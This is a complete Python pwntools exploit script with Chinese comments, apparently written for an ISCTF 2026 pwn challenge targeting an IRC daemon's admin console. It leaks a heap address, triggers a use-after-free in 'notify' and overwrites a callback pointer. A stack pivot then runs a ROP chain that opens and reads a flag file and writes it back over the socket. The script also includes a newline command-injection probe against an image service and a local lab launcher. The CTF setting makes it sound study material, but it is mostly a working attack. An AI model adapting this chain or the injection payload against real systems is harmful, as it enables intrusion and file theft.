#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ISCTF 2026 - 小蓝鲨的聊天室 (pwn, 1000)   exp

漏洞：ircd 控制台 notify 的 UAF
  msg <t>     在 slot N 分配 obj = malloc(0xa60)，obj+0x7d8 写回调指针 0x17b0
  watch N     TLS fs-0x88 = obj
  drop N      清 TLS fs-0x80[N] 并 free(obj)，但不清 fs-0x88  → dangling
  create person ...   复用该 chunk（同 size 0xa60）；第 12 个属性值写 obj+0x7d8
  notify      mov rax, fs:[fs-0x88] ; lea rdi,[rax+0x258] ; call qword ptr [rax+0x7d8]
              → 控制流劫持，rdi 指向完全可控的 0x580 字节属性值区

利用：把 [obj+0x7d8] 写成 0x4d98 (mov rsp,[rdi+0x30] ; jmp qword ptr [rdi+0x38]) 栈迁移，
      新栈落在 obj+0x258 属性值区，链为 close(0)→open(path)→read(0,buf,rdx)→write(sockfd,buf,rdx)。
      rdx 在 notify 调用点恒为 0x21(33)，直接复用。

用法：
  python3 exp.py --local
  python3 exp.py --remote HOST PORT --token <32hex>
  python3 exp.py --local --flagpath /flag --attempts 5
"""
import argparse
import os
import re
import shutil
import socket
import subprocess
import sys
import tempfile
import time

from pwn import context, log, p64, remote

context.log_level = 'error'

# ---------------------------------------------------------------- 常量（静态 vaddr）
PIVOT    = 0x4d98   # mov rsp, qword ptr [rdi+0x30] ; jmp qword ptr [rdi+0x38]
POP_RDI  = 0x12b9   # pop rdi ; ret
POP_RSI  = 0x5332   # pop rsi ; ret
POP_RAX  = 0x1001   # pop rax ; ret
SYSCALL  = 0x8f5b   # syscall ; ret

HEAP2PIE     = 0x25fe0   # pie_base = leaked_obj + 0x25fe0
OBJ_VALS     = 0x258     # 属性值区起点（notify 传入的 rdi）
OBJ_CB       = 0x7d8     # 回调指针槽
CREATE_DELTA = 0x10      # create 复用 chunk 比 msg 对象高 0x10

SYS_READ, SYS_WRITE, SYS_OPEN, SYS_CLOSE, SYS_EXIT = 0, 1, 2, 3, 60

LINE_LIMIT = 1020
CMD_PREFIX = 'create person p1 '
ATTR_BUDGET = LINE_LIMIT - len(CMD_PREFIX)

BIN_DIR = '/home/zerotwo/isctf4/chat/bin'


# ---------------------------------------------------------------- 协议封装
class Chat(object):
    def __init__(self, io, timeout=8.0):
        self.io = io
        self.buf = b''
        self.timeout = timeout

    def _pump(self, deadline):
        remain = deadline - time.time()
        if remain <= 0:
            return False
        try:
            self.io.settimeout(remain)
            d = self.io.recv(4096)
        except Exception:
            return False
        if not d:
            return False
        self.buf += d
        return True

    def recv_until(self, tok, timeout=None):
        deadline = time.time() + (timeout or self.timeout)
        while tok not in self.buf:
            if not self._pump(deadline):
                if tok in self.buf:
                    break
                raise TimeoutError('recv_until %r buf=%r' % (tok, self.buf[-200:]))
        i = self.buf.index(tok) + len(tok)
        out, self.buf = self.buf[:i], self.buf[i:]
        return out

    def send(self, d):
        self.io.send(d)

    def cmd(self, line):
        self.send(line.encode() + b'\n')
        return self.recv_until(b'ircadm> ')

    def login(self, token):
        # 先发 token 再读 banner：远程经平台代理时 banner 会被缓冲到有数据上行才送达
        # （实测静默 25s 才收到，而先发数据时 0.1s 就回），所以不能先阻塞等 banner。
        self.send(token + b'\n')
        self.recv_until(b'admin token: ')
        self.recv_until(b'ircadm> ')


# ---------------------------------------------------------------- payload
def build_create(watched, pie, path, write_fds):
    """构造 create 命令行。返回 (cmd, meta)。

    path 可以是字符串，也可以是候选路径列表。
    多候选时利用「失败的 open 不占用 fd」这一特性：close(0) 之后逐个 open 每个候选，
    存在的那个会拿到 fd=0，不存在的返回 -1 且不占 fd。因此 read(0,...) 永远读到
    第一个存在的候选（若都不存在则 fd0 仍空闲，read 失败、回送空数据，不会崩）。

    栈起点取 B+0x30（紧跟 [rdi+0x30]/[rdi+0x38] 两个指针之后），使 ROP 链从
    blob[0x30] 起与 slot0 尾部、slot1… 无缝连续。这样 slot0 的空间全部可用，
    在 1003 字符的命令行预算内能塞下约 38 个 word。
    """
    B = watched + CREATE_DELTA + OBJ_VALS          # = watched + 0x268
    newrsp = B + 0x30
    G = lambda off: pie + off

    paths = [path] if isinstance(path, str) else list(path)

    blob = bytearray(0x580)
    blob[0x20:0x28] = p64(newrsp)                  # [rdi+0x30] → 新 rsp
    blob[0x28:0x30] = p64(G(POP_RDI))              # [rdi+0x38] → 第一跳

    # chain[0] 是第一个 POP_RDI 的参数（close(0)）
    # rsi=0 与 rax=SYS_OPEN 只需在首个 open 前设置一次，后续候选只改 rdi 即可
    chain = [0, G(POP_RAX), SYS_CLOSE, G(SYSCALL)]
    arg_slots = []                                 # 每个候选 open 的 rdi 参数下标
    for k in range(len(paths)):
        if k == 0:
            chain += [G(POP_RDI), 0, G(POP_RSI), 0,
                      G(POP_RAX), SYS_OPEN, G(SYSCALL)]
        else:
            chain += [G(POP_RDI), 0, G(POP_RAX), SYS_OPEN, G(SYSCALL)]
        arg_slots.append(len(chain) - (6 if k == 0 else 4))   # = POP_RDI 的 rdi 参数位
    read_at = len(chain)
    chain += [G(POP_RDI), 0, G(POP_RSI), 0, G(POP_RAX), SYS_READ, G(SYSCALL)]
    for fd in write_fds:
        chain += [G(POP_RDI), fd, G(POP_RAX), SYS_WRITE, G(SYSCALL)]
    chain += [G(POP_RAX), SYS_EXIT, G(SYSCALL)]

    n = len(chain)
    # 读缓冲复用「已执行完」的链起始区（此时 rsp 早已推进到 read 之后，
    # 回写 newrsp 不会破坏任何尚未执行的栈内容），省掉额外空间。
    buf_addr = newrsp
    chain[read_at + 3] = buf_addr

    # 路径字符串：先塞 blob[0x00..0x20) 空隙，剩下的放到链末尾
    tail_addr = newrsp + n * 8
    path_addrs = []
    sbuf = b''                                     # 前缀空隙内容
    tbuf = b''                                     # 链末尾内容
    for p in paths:
        pb = p.encode() + b'\x00'
        if len(sbuf) + len(pb) <= 0x20:
            path_addrs.append(B + len(sbuf))
            sbuf += pb
        else:
            path_addrs.append(tail_addr + len(tbuf))
            tbuf += pb
    blob[0:len(sbuf)] = sbuf
    for k in range(len(path_addrs)):
        chain[arg_slots[k]] = path_addrs[k]

    off = 0x30
    for v in chain:
        blob[off:off + 8] = p64(v)
        off += 8
    blob[off:off + len(tbuf)] = tbuf
    # blob 基址是 watched + CREATE_DELTA + OBJ_VALS = watched + 0x268，
    # 而回调槽在 watched + OBJ_CB，故偏移 = OBJ_CB - OBJ_VALS - CREATE_DELTA = 0x570
    cb_off = OBJ_CB - OBJ_VALS - CREATE_DELTA
    blob[cb_off:cb_off + 8] = p64(G(PIVOT))

    used_end = off + len(tbuf)                      # 只算到链与尾串末尾
    # 按 0x80 槽位切片；slot10 固定覆盖 0x500..0x580（回调槽 0x570 在其中）
    slot_data = {}
    for idx in range(10):
        lo, hi = idx * 0x80, (idx + 1) * 0x80
        if lo >= used_end:
            break
        slot_data[idx] = bytes(blob[lo:min(hi, used_end)])
    slot_data[10] = bytes(blob[0x500:0x580])        # 必须整槽，含 cb
    for idx in range(11):
        if idx in slot_data and not slot_data[idx].strip(b'\x00'):
            del slot_data[idx]                     # 全零槽用占位属性省字节

    # 属性名不重要（strchr(':') 只截冒号前那段），用单字符省字节
    parts = []
    for idx in range(11):
        nm = 'abcdefghijk'[idx]
        if idx in slot_data:
            parts.append('%s:hex:%s' % (nm, slot_data[idx].hex()))
        else:
            parts.append('%s:x' % nm)
    cmd = CMD_PREFIX + ' '.join(parts)
    return cmd, dict(B=B, newrsp=newrsp, path_addr=path_addrs[0], buf=buf_addr,
                     chain_bytes=n * 8, used_end=used_end, npaths=len(paths))


def exploit_once(host, port, token, path, write_fds, verbose=True):
    try:
        io = remote(host, port)
    except Exception as e:
        if verbose:
            log.failure('connect %s:%s -> %s' % (host, port, e))
        return None

    try:
        c = Chat(io)
        c.login(token)

        c.cmd('msg AAAA')
        c.cmd('watch 0')
        leak = c.cmd('notify -v')
        m = re.search(rb'watch=0x([0-9a-fA-F]+)', leak)
        if not m:
            if verbose:
                log.failure('no leak: %r' % leak[-160:])
            return None
        watched = int(m.group(1), 16)
        pie = watched + HEAP2PIE
        c.cmd('drop 0')

        fds = list(write_fds)
        paths = [path] if isinstance(path, str) else list(path)
        cmd = meta = None
        # 先保证 fd 数量（要覆盖远程未知的 socket fd），再压缩候选路径数量。
        # 裁剪从末尾开始，所以排在前面的候选优先级最高。
        while True:
            tc, tm = build_create(watched, pie, paths, fds)
            if len(tc) <= ATTR_BUDGET:
                cmd, meta = tc, tm
                break
            if len(fds) > 2:
                fds = fds[:-1]
            elif len(paths) > 1:
                paths = paths[:-1]
            else:
                break
        if cmd is None:
            if verbose:
                log.failure('chain too long for one command line')
            return None
        if verbose:
            log.info('watched=%#x pie=%#x B=%#x chain=%dB path@%#x buf=%#x fds=%s len=%d'
                     % (watched, pie, meta['B'], meta['chain_bytes'],
                        meta['path_addr'], meta['buf'], fds, len(cmd)))

        r = c.cmd(cmd)
        if b'created' not in r:
            if verbose:
                log.failure('create failed: %r' % r[-160:])
            return None

        c.send(b'notify\n')
        out = b''
        deadline = time.time() + 6
        io.settimeout(0.5)
        while time.time() < deadline:
            try:
                d = io.recv(4096)
            except Exception:
                continue
            if not d:
                break
            out += d
            if b'ISCTF{' in out:
                break
        if b'ISCTF{' in out:
            s = out[out.index(b'ISCTF{'):]
            return s[:s.index(b'}') + 1]
        if verbose:
            log.info('no flag (%d bytes): %r' % (len(out), out[:100]))
        return None
    except Exception as e:
        if verbose:
            log.failure('exception: %s' % e)
        return None
    finally:
        try:
            io.close()
        except Exception:
            pass


# ---------------------------------------------------------------- 被动探测
def _raw(host, port, timeout=35.0):
    s = socket.socket()
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.settimeout(timeout)
    s.connect((host, port))
    return s


def probe(host, port, imgirc=None, quiet=False):
    """被动探测目标实例，打印结构化结论。不发送任何利用数据。"""
    def out(k, v):
        print('  %-34s %s' % (k, v))
    print('[probe] target %s:%d' % (host, port))

    # --- 1. banner 时序：静默 vs 先发数据
    print('\n[1] banner timing')
    t0 = time.time()
    try:
        s = _raw(host, port, 40.0)
        d = s.recv(4096)
        out('silent: first byte after', '%.2fs (%dB)' % (time.time() - t0, len(d)))
        out('silent: banner', repr(d[:90]))
        s.close()
    except Exception as e:
        out('silent: ERROR', '%s: %s' % (type(e).__name__, e))
    t0 = time.time()
    try:
        s = _raw(host, port, 20.0)
        s.send(b'PING\n')
        d = s.recv(4096)
        out('send-first: first byte after', '%.2fs (%dB)' % (time.time() - t0, len(d)))
        out('send-first: banner', repr(d[:90]))
        s.close()
    except Exception as e:
        out('send-first: ERROR', '%s: %s' % (type(e).__name__, e))

    # --- 2. 错 token 之后连接是 close 还是半关
    print('\n[2] reject semantics (wrong token)')
    try:
        s = _raw(host, port, 20.0)
        s.send(b'deadbeef' * 4 + b'\n')
        buf = b''
        while True:
            d = s.recv(4096)
            if not d:
                break
            buf += d
            if len(buf) > 8192:
                break
        out('reply', repr(buf[:120]))
        out('reply len', len(buf))
        out('EOF received', 'yes (peer closed or half-closed)')
        # 试探半关：还能不能写
        try:
            s.send(b'create person zzz\n')
            out('write after EOF', 'accepted (no exception)')
            try:
                s.settimeout(3.0)
                d2 = s.recv(4096)
                out('read after write', repr(d2[:80]) if d2 else 'EOF again (RST/closed)')
            except socket.timeout:
                out('read after write', 'TIMEOUT (connection still half-open, silent)')
            except Exception as e:
                out('read after write', '%s: %s' % (type(e).__name__, e))
        except Exception as e:
            out('write after EOF', '%s: %s' % (type(e).__name__, e))
        s.close()
    except Exception as e:
        out('ERROR', '%s: %s' % (type(e).__name__, e))

    # --- 3. token 长度上限
    print('\n[3] token length handling')
    for n in (300, 1022, 2000):
        try:
            s = _raw(host, port, 20.0)
            s.send(b'A' * n + b'\n')
            buf = b''
            while b'ircadm> ' not in buf and b'invalid token' not in buf:
                d = s.recv(4096)
                if not d:
                    break
                buf += d
            tail = buf.split(b'admin token: ')[-1][:60]
            out('send %4d A + LF -> %s' % (n, 'reply'), repr(tail))
            s.close()
        except Exception as e:
            out('send %4d -> ERROR' % n, '%s: %s' % (type(e).__name__, e))

    # --- 4. imgirc BAN 注入（需要 imgirc 端口）
    print('\n[4] imgirc BAN injection')
    if not imgirc:
        out('status', 'skipped (no imgirc port given; platform does not expose it)')
    else:
        ih, ip = imgirc
        try:
            probe_ban(ih, int(ip), host, port, out)
        except Exception as e:
            out('status', 'ERROR %s: %s' % (type(e).__name__, e))
    return True


def probe_ban(ih, ip, host, port, out):
    def ban(name_bytes):
        s = socket.socket()
        s.settimeout(20.0)
        s.connect((ih, ip))
        s.sendall(b'BAN ' + name_bytes + b'\n')
        buf = b''
        while b'\n' not in buf:
            try:
                d = s.recv(4096)
            except socket.timeout:
                s.close()
                return b'<TIMEOUT>'
            if not d:
                break
            buf += d
        s.close()
        return buf.split(b'\n')[0]

    # 4a. 字符集
    accepted = []
    s = socket.socket()
    s.settimeout(20.0)
    s.connect((ih, ip))
    for b in list(range(0x21, 0x100)):
        if b in (0x0a, 0x0d):
            continue
        s.sendall(b'BAN a' + bytes([b]) + b'a\n')
        buf = b''
        while b'\n' not in buf:
            try:
                d = s.recv(4096)
            except socket.timeout:
                break
            if not d:
                break
            buf += d
        if b'200' in buf:
            accepted.append(b)
    s.close()
    out('charset accepted (0x21-0xff)', '%d bytes' % len(accepted))
    special = [b for b in accepted if not (0x30 <= b <= 0x39 or 0x41 <= b <= 0x5a or 0x61 <= b <= 0x7a)]
    out('non-alnum accepted', ' '.join('%#x' % b for b in special) or 'NONE')
    injectable = [b for b in (0x0a, 0x0d, 0x20, 0x3a, 0x3b, 0x09, 0x00) if b in accepted]
    out('injectable bytes accepted', ' '.join('%#x' % b for b in injectable) or 'NONE -> no injection')

    # 4b. 注入尝试：若 \n 未被滤，后半句会变成独立命令
    payload = b'zz\ndelete person probevictim'
    out('attack payload', repr(payload))
    out('  BAN reply', repr(ban(payload)))
    out('  verdict', 'if charset above says NONE, \\n was consumed as line terminator,'
                     ' only "zz" reached 0x16f0 -> no injection')


# ---------------------------------------------------------------- 本地区
def free_port():
    s = socket.socket()
    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    s.bind(('127.0.0.1', 0))
    p = s.getsockname()[1]
    s.close()
    return p


def port_listening(port):
    """读 /proc/net/tcp 判断端口是否处于 LISTEN，避免 connect 探测。

    注意：绝不能 connect 后立刻 close —— ircd 给已关闭的 socket 写 banner 会收到
    SIGPIPE 直接被打死（实测退出码 -13）。这是早期几十轮 "Could not connect" 的元凶。
    """
    for path in ('/proc/net/tcp', '/proc/net/tcp6'):
        try:
            with open(path) as f:
                next(f)
                for line in f:
                    p = line.split()
                    if len(p) < 4 or p[3] != '0A':      # 0A = TCP_LISTEN
                        continue
                    if int(p[1].split(':')[1], 16) == port:
                        return True
        except (OSError, StopIteration, ValueError):
            continue
    return False


def wait_listen(port, timeout=10.0):
    end = time.time() + timeout
    while time.time() < end:
        if port_listening(port):
            return True
        time.sleep(0.01)
    return False


class LocalLab(object):
    """自起 ircd + imgirc，独立 rundir + 随机端口。"""

    def __init__(self, rundir=None, verbose=True, imgirc=True):
        # 只有自己 mkdtemp 出来的目录才允许删；--rundir 指定的用户目录绝不 rmtree
        self._owned = rundir is None
        self.rundir = rundir or tempfile.mkdtemp(prefix='chatlab-')
        self.verbose = verbose
        self.imgirc = imgirc
        self.procs = []
        self.port = None
        self.imgport = None

    def start(self):
        os.makedirs(self.rundir, exist_ok=True)
        # flag 放 ircd 的 CWD（= rundir）；已存在则保留，不覆盖用户的东西
        dst = os.path.join(self.rundir, 'flag')
        if not os.path.exists(dst):
            src = os.path.join(BIN_DIR, 'flag')
            with open(dst, 'wb') as f:
                f.write(open(src, 'rb').read() if os.path.exists(src)
                        else b'ISCTF{localtest}\n')

        self.port = free_port()
        self.imgport = free_port()
        env = dict(os.environ)
        env['CHAT_RUNDIR'] = self.rundir
        env['IRCD_PORT'] = str(self.port)
        env['IMGIRC_PORT'] = str(self.imgport)
        env.pop('IRCADM_TOKEN', None)

        p = subprocess.Popen([os.path.join(BIN_DIR, 'ircd')], env=env, cwd=self.rundir,
                             stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        self.procs.append(p)

        tok = os.path.join(self.rundir, 'admin.token')
        end = time.time() + 10
        while time.time() < end:
            if p.poll() is not None:
                raise RuntimeError('ircd exited rc=%s' % p.returncode)
            if os.path.exists(tok):
                try:
                    if len(open(tok, 'rb').read()) >= 32:
                        break
                except Exception:
                    pass
            time.sleep(0.02)

        if self.imgirc:
            q = subprocess.Popen([os.path.join(BIN_DIR, 'imgirc')], env=env, cwd=self.rundir,
                                 stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.procs.append(q)

        if not wait_listen(self.port):
            raise RuntimeError('ircd not listening on %d' % self.port)
        if self.imgirc:
            wait_listen(self.imgport, timeout=3.0)

        if self.verbose:
            log.info('lab up: rundir=%s ircd=127.0.0.1:%d imgirc=127.0.0.1:%d'
                     % (self.rundir, self.port, self.imgport))
        return self

    def token(self):
        return open(os.path.join(self.rundir, 'admin.token'), 'rb').read().strip()

    def flagpath(self):
        return os.path.join(self.rundir, 'flag')

    def stop(self):
        for p in reversed(self.procs):
            try:
                p.terminate()
            except Exception:
                pass
        for p in reversed(self.procs):
            try:
                p.wait(timeout=2)
            except Exception:
                try:
                    p.kill()
                except Exception:
                    pass
        self.procs = []

    def destroy(self):
        self.stop()
        if self._owned:
            shutil.rmtree(self.rundir, ignore_errors=True)


# ---------------------------------------------------------------- main
def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--local', action='store_true')
    ap.add_argument('--remote', nargs=2, metavar=('HOST', 'PORT'))
    ap.add_argument('--token', default=None)
    ap.add_argument('--rundir', default=None)
    ap.add_argument('--flagpath', default=None)
    ap.add_argument('--fds', default='4,5')
    ap.add_argument('--paths-per-try', type=int, default=3,
                    help='远程每次尝试塞进同一条链的候选路径数（受命令行 1003 字节预算限制）')
    ap.add_argument('--attempts', type=int, default=3)
    ap.add_argument('--no-imgirc', action='store_true')
    ap.add_argument('--probe', action='store_true',
                    help='只做被动探测并打印结构化结论（banner 时序 / reject 语义 / token 上限 / BAN 注入）')
    ap.add_argument('--imgirc', nargs=2, metavar=('HOST', 'PORT'),
                    help='--probe 时顺带探测 imgirc 的 BAN 注入（平台通常不暴露）')
    ap.add_argument('--keep', action='store_true')
    ap.add_argument('--quiet', action='store_true')
    args = ap.parse_args()
    verbose = not args.quiet
    if verbose:
        context.log_level = 'info'
    fds = tuple(int(x) for x in args.fds.split(',') if x.strip())
    attempts = max(1, args.attempts)

    if args.probe:
        if not args.remote:
            print('[-] --probe 需要 --remote HOST PORT。')
            return 2
        probe(args.remote[0], int(args.remote[1]), args.imgirc, quiet=args.quiet)
        return 0

    if args.remote:
        host, port = args.remote[0], int(args.remote[1])
        if not args.token:
            print('[-] 远程模式必须给 --token <32 hex>。\n'
                  '    需要平台提供的 admin token，或容器内 $CHAT_RUNDIR/admin.token 的内容。')
            return 2
        token = args.token.encode()
        all_paths = [args.flagpath] if args.flagpath else [
            # 按「最可能」排序：附件 zip 里 flag 与 ircd 同目录 → CWD 相对路径最可能
            'flag', '/flag', '/app/flag', '/run/chatroom/flag', '/home/ctf/flag',
            './flag', '/tmp/flag', '/root/flag', '/srv/flag', '/data/flag']
        # 命令行预算只容得下 2~3 个候选（每条候选 open 占 ~24 字节 hex）。
        # 所以把候选分成若干组，按 attempts 轮换，扩大覆盖。
        per = max(1, int(getattr(args, 'paths_per_try', 2) or 2))
        groups = [all_paths[i:i + per] for i in range(0, len(all_paths), per)]
        for i in range(attempts):
            g = groups[i % len(groups)]
            if verbose:
                log.info('--- remote attempt %d/%d paths=%s ---' % (i + 1, attempts, g))
            f = exploit_once(host, port, token, g, fds, verbose)
            if f:
                print('FLAG:', f.decode(errors='replace'))
                return 0
        print('[-] all candidate paths failed (groups=%d)' % len(groups))
        return 1

    # ---------- 本地
    ok = 0
    for i in range(attempts):
        lab = LocalLab(rundir=args.rundir, verbose=verbose, imgirc=not args.no_imgirc)
        try:
            lab.start()
            token = args.token.encode() if args.token else lab.token()
            path = args.flagpath or lab.flagpath()
            if verbose:
                log.info('--- attempt %d/%d ---' % (i + 1, attempts))
            f = exploit_once('127.0.0.1', lab.port, token, path, fds, verbose)
            if f:
                print('FLAG:', f.decode(errors='replace'))
                ok += 1
        except Exception as e:
            if verbose:
                log.failure('lab error: %s' % e)
        finally:
            if args.keep:
                lab.stop()
            else:
                lab.destroy()
    if verbose:
        log.info('local success %d/%d' % (ok, attempts))
    return 0 if ok else 1


if __name__ == '__main__':
    sys.exit(main())
